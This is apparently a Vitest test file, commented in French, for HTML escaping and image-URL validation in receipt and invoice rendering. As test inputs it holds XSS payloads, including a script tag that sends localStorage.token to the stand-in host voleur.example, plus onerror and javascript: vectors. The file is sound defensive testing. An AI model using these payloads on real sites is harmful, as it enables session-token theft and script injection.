import { describe, it, expect } from "vitest";
import { esc, escImage } from "../securite";

describe("sécurité — échappement HTML des reçus et factures", () => {
  it("neutralise une balise script dans un nom de produit", () => {
    const attaque = '<script>fetch("https://voleur.example/"+localStorage.token)</script>';
    const sortie = esc(attaque);
    expect(sortie).not.toContain("<script");
    expect(sortie).toContain("&lt;script&gt;");
  });

  it("neutralise une image piégée (le cas le plus courant)", () => {
    const attaque = '<img src=x onerror="alert(1)">';
    expect(esc(attaque)).not.toMatch(/<img/);
  });

  it("neutralise une sortie d'attribut (guillemets)", () => {
    expect(esc('" onmouseover="alert(1)')).not.toContain('"');
    expect(esc("' onfocus='x")).not.toContain("'");
  });

  it("laisse le texte normal parfaitement lisible", () => {
    expect(esc("Pneu 275/70 R16 — Koffi & Fils")).toBe("Pneu 275/70 R16 — Koffi &amp; Fils");
    expect(esc("CDI AP200 YX")).toBe("CDI AP200 YX");
  });

  it("gère les valeurs vides sans planter", () => {
    expect(esc(null)).toBe("");
    expect(esc(undefined)).toBe("");
    expect(esc(0)).toBe("0");
  });
});

describe("sécurité — images de logo et de produit", () => {
  it("accepte une vraie image encodée", () => {
    const img = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUg==";
    expect(escImage(img)).toBe(img);
  });

  it("refuse une URL javascript déguisée en logo", () => {
    expect(escImage("javascript:alert(1)")).toBe("");
    expect(escImage('x" onerror="alert(1)')).toBe("");
    expect(escImage("data:text/html;base64,PHNjcmlwdD4=")).toBe("");
  });

  it("refuse une image externe (fuite d'information)", () => {
    expect(escImage("https://voleur.example/pixel.png")).toBe("");
  });
});
